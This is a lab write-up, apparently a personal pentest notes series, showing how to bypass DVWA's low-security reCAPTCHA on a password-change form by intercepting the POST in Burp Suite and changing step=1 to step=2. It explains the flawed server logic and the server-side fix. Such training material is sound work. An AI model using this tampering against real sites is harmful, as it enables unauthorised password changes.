# DVWA — Insecure CAPTCHA (Low Security)

> **Lab Date:** April 2026  
> **Platform:** DVWA (Damn Vulnerable Web Application)  
> **Security Level:** Low  
> **Category:** Broken Access Control / Insecure Client-Side Trust  

---

## Lab Environment

| Role | Machine | OS | IP |
|---|---|---|---|
| Attacker | ThinkPad T14s | Kali Linux | `192.168.10.148` |
| Victim | MacBook Air 2015 | Ubuntu Server 24.04 + DVWA | `192.168.10.145` |
| Network | Isolated lab — rooted Telstra DJA0231 | — | `192.168.10.0/24` |

---

## Objective

Bypass the reCAPTCHA verification on a password change form without solving the CAPTCHA challenge.

---

## Background — What Is Insecure CAPTCHA?

CAPTCHA (Completely Automated Public Turing test to tell Computers and Humans Apart) is designed to prevent automated bots from performing actions on a website. In this case, DVWA uses Google reCAPTCHA v2 to protect a password change form.

The vulnerability exists because the server uses a **client-controlled parameter (`step`)** to determine whether the CAPTCHA has already been verified. Instead of calling Google's API to validate the CAPTCHA token server-side, it simply trusts whatever the browser sends.

> **Core principle:** Never trust the client to tell the server what stage of a process it's at.

---

## Setup — reCAPTCHA API Keys

DVWA requires real reCAPTCHA API keys to render the CAPTCHA challenge. Without them the module throws an error.

**Steps taken:**

1. Registered a reCAPTCHA v2 key at `https://www.google.com/recaptcha/admin/create`
   - Type: **Challenge (v2)** — "I'm not a robot" checkbox
   - Domain: `192.168.10.145`

2. SSH'd into the victim box and edited the DVWA config:

```bash
ssh lab@192.168.10.145
sudo nano /var/www/html/dvwa/config/config.inc.php
```

3. Replaced the `getenv()` placeholder lines with the actual keys:

```php
$_DVWA[ 'recaptcha_public_key' ]  = 'YOUR_SITE_KEY';
$_DVWA[ 'recaptcha_private_key' ] = 'YOUR_SECRET_KEY';
```

> ⚠️ **Never commit real API keys to GitHub.** Keys above are redacted — use your own from the reCAPTCHA admin console.

---

## Tool Setup — Burp Suite

Used Burp Suite Community Edition on Kali to intercept and modify HTTP requests.

- Opened Burp Suite: `burpsuite &`
- Confirmed proxy listener on `127.0.0.1:8080`
- Used **Burp's built-in browser** (Proxy → Open Browser) to avoid Firefox proxy config issues
- Navigated to `http://192.168.10.145/dvwa/vulnerabilities/captcha/`

---

## Attack — CAPTCHA Bypass

### Step 1 — Observe the normal request

With Burp intercept ON, submitted the password change form **without ticking the reCAPTCHA box.**

Burp captured the following POST request:

```
POST /dvwa/vulnerabilities/captcha/ HTTP/1.1
Host: 192.168.10.145
Content-Type: application/x-www-form-urlencoded

step=1&password_new=hacked&password_conf=hacked&g-recaptcha-response=&Change=Change
```

**Key observations:**
- `step=1` — server is told this is the first step (CAPTCHA not yet solved)
- `g-recaptcha-response=` — empty, meaning no CAPTCHA token was generated
- The server should reject this — but let's see what happens if we lie to it

---

### Step 2 — Modify the request

In Burp's intercept window, changed the parameter:

```
step=1  →  step=2
```

Modified request:

```
step=2&password_new=hacked&password_conf=hacked&g-recaptcha-response=&Change=Change
```

Forwarded the request.

---

### Step 3 — Result

```
✅ Password Changed.
```

The server accepted the request and changed the password — **without any CAPTCHA being solved.**

---

## Why It Worked

The server logic on Low security looks something like this:

```php
if( $_POST['step'] == '1' ) {
    // Show CAPTCHA
}

if( $_POST['step'] == '2' ) {
    // CAPTCHA "already done" — just change the password
    // No verification with Google's API
}
```

The server blindly trusts the `step` parameter sent by the client. By changing `step=1` to `step=2`, we told the server the CAPTCHA was already completed — and it believed us.

The `g-recaptcha-response` token (which Google would use to verify a real CAPTCHA solve) was completely empty and the server never checked it.

---

## Impact

An attacker who can intercept or craft HTTP requests can:

- Bypass CAPTCHA protection entirely
- Automate password change requests at scale
- Chain this with a stolen session cookie to silently change a victim's password

---

## The Fix (What Secure Code Looks Like)

The server should **never trust a client-side step parameter.** Instead it should:

1. Receive the `g-recaptcha-response` token from the form
2. Send it to Google's verification API:
   ```
   https://www.google.com/recaptcha/api/siteverify
   ```
3. Only proceed if Google responds with `"success": true`
4. Never expose step logic that can be manipulated client-side

---

## Key Takeaways

| Concept | Lesson |
|---|---|
| Client-side trust | Never use client-controlled parameters to manage server-side security logic |
| CAPTCHA implementation | The CAPTCHA token must be verified server-side via Google's API — not assumed |
| Burp Suite | Intercepting and modifying POST parameters is a fundamental web app pentesting skill |
| Parameter tampering | Changing a single parameter value (`step=1` → `step=2`) was enough to fully bypass this control |

---

## Tools Used

| Tool | Purpose |
|---|---|
| Burp Suite Community | Intercept and modify HTTP requests |
| Firefox / Burp Browser | Browse target application |
| SSH | Remote access to victim machine |

---

## Next Module

**CSRF (Cross-Site Request Forgery) — Low Security**

---

*Part of the `dvwa-pentest-notes` lab series — [github.com/cybersandhu](https://github.com/cybersandhu)*
